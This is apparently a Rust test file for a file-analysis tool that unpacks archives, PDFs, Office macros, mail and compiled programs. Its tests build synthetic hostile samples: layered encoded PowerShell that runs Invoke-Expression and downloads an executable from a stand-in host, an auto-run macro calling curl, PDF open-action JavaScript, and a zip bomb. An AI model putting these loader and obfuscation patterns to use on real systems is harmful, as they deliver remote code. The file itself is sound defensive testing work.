//! Everything that is packed, hidden or encoded in another file.

mod common;

use std::{fs, io::{Cursor, Write}, path::{Path, PathBuf}, process::Command, time::Instant};

use common::blocks;
use flate2::{Compression, write::{DeflateEncoder, GzEncoder, ZlibEncoder}};
use residue_analyze::{Family, Report, bytes_named, code, inside};
use zip::{ZipWriter, write::SimpleFileOptions};

const SECRET: &str = "https://fern.example/secret";

fn zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, bytes) in entries {
        writer.start_file(*name, SimpleFileOptions::default()).unwrap();
        writer.write_all(bytes).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn can(report: &Report, title: &str) -> bool {
    report.abilities.iter().any(|ability| ability.title == title)
}

fn names(report: &Report) -> Vec<&str> {
    report.contents.iter().map(|entry| entry.name.as_str()).collect()
}

/// A folder of its own that is gone afterwards.
struct Folder(PathBuf);

impl Folder {
    fn new(name: &str) -> Self {
        let path = std::env::temp_dir().join(format!("RSTest_inside_{name}_{}", std::process::id()));
        fs::create_dir_all(&path).unwrap();
        Self(path)
    }
    /// Runs a tool of Windows in it and reads what it made.
    fn made(&self, tool: &str, arguments: &[&str], result: &str) -> Vec<u8> {
        let done = Command::new(tool).args(arguments).current_dir(&self.0).output().unwrap();
        assert!(done.status.success(), "{tool}: {}{}", String::from_utf8_lossy(&done.stdout), String::from_utf8_lossy(&done.stderr));
        fs::read(self.0.join(result)).unwrap()
    }
}

impl Drop for Folder {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn text() -> String {
    (0..4000).map(|line| format!("Line {line} of the fern\n")).collect()
}

#[test]
fn archives_in_archives_are_opened_and_found_again() {
    let deepest = zip(&[("run.ps1", format!("iwr {SECRET}").as_bytes()), ("b.txt", b"two")]);
    let whole = zip(&[("a.txt", b"one"), ("inner.zip", &deepest)]);
    let report = bytes_named(&whole, "outer.zip");
    assert_eq!(names(&report), ["a.txt", "inner.zip", "run.ps1", "b.txt"]);
    let script = &report.contents[2];
    assert_eq!((script.family, script.at.as_slice()), (Family::Script, &[1, 0][..]));
    let (bytes, name) = inside::find(&whole, "outer.zip", &script.at).unwrap();
    assert_eq!((name.as_str(), bytes_named(&bytes, &name).sha256), ("run.ps1", script.sha256.clone()));
    assert!(!can(&report, "Download from the internet"), "the files of an archive speak for themselves");
    assert!(inside::find(&whole, "outer.zip", &[1, 9]).is_err());
}

#[test]
fn every_usual_archive_is_opened() {
    let folder = Folder::new("archives");
    fs::create_dir_all(folder.0.join("in")).unwrap();
    fs::write(folder.0.join("in/text.txt"), text()).unwrap();
    fs::write(folder.0.join("in/small.js"), "eval(1)").unwrap();
    // Windows has its own tar, and it writes most of them.
    let tar = r"C:\Windows\System32\tar.exe";
    for (result, format) in [("a.7z", "--format=7zip"), ("a.tar", "--format=ustar"), ("a.pax", "--format=pax"), ("a.zip", "--format=zip"), ("a.iso", "--format=iso9660")] {
        let made = folder.made(tar, &["-c", format, "-f", result, "in"], result);
        check(&bytes_named(&made, result), result);
    }
    for (result, filter) in [("a.tar.gz", "-z"), ("a.tar.bz2", "-j"), ("a.tar.xz", "-J"), ("a.tar.zst", "--zstd")] {
        let made = folder.made(tar, &["-c", filter, "-f", result, "in"], result);
        check(&bytes_named(&made, result), result);
    }
    fs::write(folder.0.join("list.txt"), "in\\text.txt\nin\\small.js\n").unwrap();
    for kind in ["MSZIP", "LZX", "NONE"] {
        let made = folder.made("makecab", &["/D", if kind == "NONE" { "Compress=OFF" } else { "Compress=ON" }, "/D", &format!("CompressionType={}", if kind == "NONE" { "MSZIP" } else { kind }), "/D", "CompressionMemory=21", "/D", "CabinetName1=a.cab", "/D", "DiskDirectory1=.", "/F", "list.txt"], "a.cab");
        check(&bytes_named(&made, "a.cab"), kind);
    }

    fn check(report: &Report, what: &str) {
        let of = |name: &str| report.contents.iter().find(|entry| entry.name.to_lowercase().ends_with(name)).unwrap_or_else(|| panic!("{what}: {:?} {:?}", report.contents, report.gaps));
        assert_eq!(of("text.txt").sha256, bytes_named(text().as_bytes(), "").sha256, "{what}: {:?}", report.gaps);
        assert_eq!(of("small.js").family, Family::Script, "{what}");
        assert!(report.gaps.is_empty(), "{what}: {:?}", report.gaps);
    }
}

#[test]
fn locked_archives_open_with_the_usual_password_and_say_so_if_not() {
    let locked = |password: &str| {
        let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
        writer.start_file("sample.txt", SimpleFileOptions::default().with_aes_encryption(zip::AesMode::Aes256, password)).unwrap();
        writer.write_all(b"hello fern").unwrap();
        writer.finish().unwrap().into_inner()
    };
    let report = bytes_named(&locked("infected"), "a.zip");
    assert_eq!((report.contents[0].size, report.contents[0].gap.clone()), (10, None));
    let report = bytes_named(&locked("something else"), "a.zip");
    assert_eq!(report.contents[0].gap.as_deref(), Some("Needs a password"));
    assert_eq!(report.gaps, ["1 files inside could not be opened"]);
}

#[test]
fn bombs_do_not_go_off() {
    let mut writer = DeflateEncoder::new(Vec::new(), Compression::fast());
    let zeros = vec![0u8; 1 << 20];
    (0..600).for_each(|_| writer.write_all(&zeros).unwrap());
    drop(writer);
    let mut one = GzEncoder::new(Vec::new(), Compression::fast());
    (0..600).for_each(|_| one.write_all(&zeros).unwrap());
    let one = one.finish().unwrap();
    let begun = Instant::now();
    let report = bytes_named(&one, "bomb.gz");
    assert_eq!(report.contents[0].gap.as_deref(), Some("Unpacks to more than 512 MB"));
    // An archive in an archive in an archive, and so on.
    let mut deep = zip(&[("end.txt", b"end")]);
    for _ in 0..20 {
        deep = zip(&[("next.zip", &deep)]);
    }
    let report = bytes_named(&deep, "deep.zip");
    assert_eq!(report.contents.len(), inside::DEEPEST);
    assert!(begun.elapsed().as_secs() < 30, "{:?}", begun.elapsed());
}

#[test]
fn hidden_layers_of_scripts_are_shown() {
    use base64::{Engine, engine::general_purpose::STANDARD};
    let wide = |text: &str| STANDARD.encode(text.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>());
    // The last layer is packed, the second one is encoded in the first one.
    let mut packed = DeflateEncoder::new(Vec::new(), Compression::best());
    packed.write_all(format!("New-Service -Name Fern; Invoke-WebRequest {SECRET} -OutFile a.exe").as_bytes()).unwrap();
    let second = format!("$fern = '{}'; IEX (New-Object IO.Compression.DeflateStream $fern)", STANDARD.encode(packed.finish().unwrap()));
    let report = bytes_named(format!("powershell -enc {}", wide(&second)).as_bytes(), "start.bat");
    assert_eq!(report.contents.len(), 2, "{:?}", report.contents);
    assert_eq!((report.contents[0].name.as_str(), report.contents[1].at.as_slice()), ("Base64 in line 1.ps1", &[0, 0][..]));
    assert!(can(&report, "Install or change services") && can(&report, "Download from the internet"), "{:?}", report.abilities);
    assert!(report.mentions.urls.iter().any(|url| url == SECRET), "{:?}", report.mentions.urls);

    let torn = "$a = 'Inv'+'oke-Ex'+'pre'+'ssion'; & $a (\"{1}{0}\" -f 'load','Down'); [char]104+[char]105";
    let report = bytes_named(torn.as_bytes(), "a.ps1");
    let (whole, _) = inside::find(torn.as_bytes(), "a.ps1", &report.contents[0].at).unwrap();
    assert_eq!(String::from_utf8(whole).unwrap(), "$a = 'Invoke-Expression'; & $a ('Download'); 'hi'");
    assert!(can(&report, "Run text as code"));
}

#[test]
fn a_pdf_shows_its_packed_scripts_and_files() {
    let packed = |bytes: &[u8]| { let mut writer = ZlibEncoder::new(Vec::new(), Compression::best()); writer.write_all(bytes).unwrap(); writer.finish().unwrap() };
    let mut pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n".to_vec();
    let mut add = |head: &str, content: &[u8]| {
        writeln!(pdf, "{head} /Length {} >> stream", content.len()).unwrap();
        pdf.extend(content);
        pdf.extend(b"\nendstream endobj\n");
    };
    // The action is in an object that is packed in another one.
    let objects = b"2 0 << /S /JavaScript /JS 5 0 R >>";
    add("4 0 obj << /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", &packed(objects));
    add("5 0 obj << /Filter /FlateDecode", &packed(format!("app.launchURL('{SECRET}')").as_bytes()));
    add("7 0 obj << /Type /EmbeddedFile /Filter /FlateDecode", &packed(b"MZ not really"));
    pdf.extend(b"6 0 obj << /Type /Filespec /F (invoice.exe) /EF << /F 7 0 R >> >> endobj\n");
    let report = bytes_named(&pdf, "a.pdf");
    assert_eq!(names(&report), ["Script in object 5.js", "invoice.exe"]);
    assert!(can(&report, "Run JavaScript") && can(&report, "Do something when opened") && can(&report, "Carry other files"), "{:?}", report.abilities);
    assert!(report.mentions.urls.iter().any(|url| url == SECRET));
}

/// Office packs its texts in pieces. This writes them without making them smaller.
fn office(bytes: &[u8]) -> Vec<u8> {
    let mut found = vec![1];
    for part in bytes.chunks(3600) {
        let tokens: Vec<u8> = part.chunks(8).flat_map(|eight| [&[0][..], eight].concat()).collect();
        found.extend((0xb000 | (tokens.len() - 1) as u16).to_le_bytes());
        found.extend(tokens);
    }
    found
}

fn macros(text: &str) -> Vec<u8> {
    let mut list = Vec::new();
    let mut add = |kind: u16, data: &[u8]| { list.extend(kind.to_le_bytes()); list.extend((data.len() as u32).to_le_bytes()); list.extend(data); };
    add(0x19, b"Fern");
    add(0x1a, b"Fern");
    add(0x31, &4u32.to_le_bytes());
    let mut file = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    file.create_storage("/VBA").unwrap();
    file.create_stream("/VBA/dir").unwrap().write_all(&office(&list)).unwrap();
    file.create_stream("/VBA/Fern").unwrap().write_all(&[b"junk".to_vec(), office(text.as_bytes())].concat()).unwrap();
    file.into_inner().into_inner()
}

#[test]
fn macros_are_shown_as_text() {
    let text = format!("Attribute VB_Name = \"Fern\"\r\nSub Document_Open()\r\n  Shell \"curl {SECRET}\"\r\nEnd Sub\r\n");
    let old = macros(&text);
    let report = bytes_named(&old, "a.doc");
    assert_eq!(report.contents[0].name, "Fern.bas", "{:?}", report.contents);
    assert_eq!(inside::find(&old, "a.doc", &[0]).unwrap().0, text.as_bytes());
    let word = zip(&[("[Content_Types].xml", b"<x/>"), ("word/document.xml", b"<x/>"), ("word/vbaProject.bin", &old)]);
    for report in [report, bytes_named(&word, "a.docm")] {
        assert!(can(&report, "Run macros") && can(&report, "Do something when opened") && can(&report, "Start other programs"), "{:?}", report.abilities);
        assert!(report.mentions.urls.iter().any(|url| url == SECRET));
    }
}

#[test]
fn a_mail_shows_what_is_attached() {
    let mail = "From: a@fern.example\r\nTo: b@fern.example\r\nSubject: Hello\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"XX\"\r\n\r\n--XX\r\nContent-Type: text/plain\r\n\r\nHello\r\n--XX\r\nContent-Type: application/octet-stream; name=\"a.bat\"\r\nContent-Disposition: attachment; filename=\"a.bat\"\r\nContent-Transfer-Encoding: base64\r\n\r\nc3RhcnQgY2FsYw==\r\n--XX--\r\n";
    let report = bytes_named(mail.as_bytes(), "a.eml");
    let attached = report.contents.iter().find(|entry| entry.name == "a.bat").unwrap_or_else(|| panic!("{:?}", report.contents));
    assert_eq!(attached.family, Family::Script);
    assert_eq!(inside::find(mail.as_bytes(), "a.eml", &attached.at).unwrap().0, b"start calc");
}

fn data(name: &str) -> Vec<u8> {
    fs::read(Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/data").join(name)).unwrap()
}

#[test]
fn java_and_python_show_their_code() {
    let class = data("Sample.class");
    let report = bytes_named(&class, "Sample.class");
    assert!(can(&report, "Start other programs"), "{:?}", report.imports);
    let code = code::functions(&class);
    let found = &code.functions;
    let pick = found.iter().find(|own| own.name == "Sample::pick").unwrap();
    assert_eq!(pick.callers, 1);
    let own = blocks(&class, &code, pick.address);
    assert!(own[0].steps.iter().any(|step| step.text.starts_with("lookupswitch") || step.text.starts_with("tableswitch")));
    assert_eq!((own[0].address, own[0].next.len()), (pick.address, 3), "{own:?}");
    let main = found.iter().find(|own| own.name == "Sample::main").unwrap();
    let steps: Vec<_> = blocks(&class, &code, main.address).into_iter().flat_map(|block| block.steps).collect();
    assert!(steps.iter().any(|step| step.text == "invokevirtual java.lang.Runtime::exec") && steps.iter().any(|step| step.note.as_deref() == Some("\"https://fern.example/x\"")) && steps.iter().any(|step| step.target == Some(pick.address)), "{steps:?}");
    assert!(can(&bytes_named(&zip(&[("META-INF/MANIFEST.MF", b"Main-Class: Sample\n"), ("Sample.class", &class)]), "a.jar"), "Start other programs"));

    let module = data("sample.pyc");
    let report = bytes_named(&module, "sample.pyc");
    let text = String::from_utf8(inside::find(&module, "sample.pyc", &[0]).unwrap().0).unwrap();
    assert!(["fetch", "urlopen", "https://fern.example/py", "main"].iter().all(|word| text.contains(word)), "{text}");
    assert_eq!(report.gaps, ["Python code is shown as names and texts, not as its source"]);
}

#[test]
fn a_dotnet_program_shows_its_methods_and_files() {
    let folder = Folder::new("dotnet");
    fs::write(folder.0.join("Sample.cs"), data("Sample.cs")).unwrap();
    // Some tools carry packed libraries in a program like this.
    let mut packed = DeflateEncoder::new(Vec::new(), Compression::best());
    packed.write_all(b"hello from inside, hello from inside").unwrap();
    fs::write(folder.0.join("own.txt.compressed"), packed.finish().unwrap()).unwrap();
    let program = folder.made(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", &["/nologo", "/out:RSTest_net.exe", "/resource:own.txt.compressed", "Sample.cs"], "RSTest_net.exe");
    let report = bytes_named(&program, "a.exe");
    assert_eq!(names(&report), ["own.txt"]);
    assert_eq!(report.contents[0].size, 36);
    assert!(can(&report, "Start other programs") && can(&report, "Read keys pressed in other windows"), "{:?}", report.abilities);
    let code = code::functions(&program);
    let found = &code.functions;
    let pick = found.iter().find(|own| own.name == "Fern.Sample::Pick").unwrap_or_else(|| panic!("{found:?}"));
    assert_eq!(pick.callers, 1);
    let own = blocks(&program, &code, pick.address);
    assert!(own.iter().any(|block| block.next.iter().filter(|(way, _)| *way == code::Way::Case).count() >= 4), "{own:?}");
    let main = found.iter().find(|own| own.name == "Fern.Sample::Main").unwrap();
    assert!(main.uses.iter().any(|name| name == "System.Diagnostics.Process::Start"));
    let steps: Vec<_> = blocks(&program, &code, main.address).into_iter().flat_map(|block| block.steps).collect();
    assert!(steps.iter().any(|step| step.note.as_deref() == Some("\"Fern says \"")) && steps.iter().any(|step| step.text == "call Fern.Sample::Pick" && step.target == Some(pick.address)), "{steps:?}");
    assert_eq!(code::alike(&program, &program).share, 100);
}

/// Everything that can be opened, broken in many places. It must always answer.
#[test]
fn damaged_files_never_stop_the_unpacking() {
    use rayon::prelude::*;
    let folder = Folder::new("damaged");
    fs::write(folder.0.join("text.txt"), text()).unwrap();
    fs::write(folder.0.join("list.txt"), "text.txt\n").unwrap();
    fs::write(folder.0.join("Sample.cs"), data("Sample.cs")).unwrap();
    let tar = r"C:\Windows\System32\tar.exe";
    let mut samples = vec![("a.class", data("Sample.class")), ("a.pyc", data("sample.pyc")), ("a.doc", macros("Sub AutoOpen()\r\nEnd Sub\r\n"))];
    for (name, flag) in [("a.7z", "--format=7zip"), ("a.iso", "--format=iso9660"), ("a.tar", "--format=ustar"), ("a.tar.xz", "-J"), ("a.tar.zst", "--zstd"), ("a.tar.bz2", "-j")] {
        samples.push((name, folder.made(tar, &["-c", flag, "-f", name, "text.txt"], name)));
    }
    samples.push(("a.cab", folder.made("makecab", &["/D", "CompressionType=LZX", "/D", "CabinetName1=a.cab", "/D", "DiskDirectory1=.", "/F", "list.txt"], "a.cab")));
    samples.push(("a.exe", folder.made(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", &["/nologo", "/out:RSTest_net.exe", "Sample.cs"], "RSTest_net.exe")));
    samples.par_iter().for_each(|(name, bytes)| {
        let mut seed = 77u32;
        let mut random = move || { seed ^= seed << 13; seed ^= seed >> 17; seed ^= seed << 5; seed as usize };
        for round in 0..80 {
            let mut broken = bytes.clone();
            for _ in 0..=round % 8 {
                let at = random() % if round % 2 == 0 { broken.len() } else { broken.len().min(1024) };
                broken[at] = random() as u8;
            }
            if round % 5 == 0 {
                broken.truncate(random() % broken.len());
            }
            bytes_named(&broken, name);
            if matches!(*name, "a.exe" | "a.class") {
                let code = code::functions(&broken);
                assert!(code.outline.is_sound(code.functions.len()));
                code.functions.iter().take(5).for_each(|own| { blocks(&broken, &code, own.address); });
            }
        }
    });
}
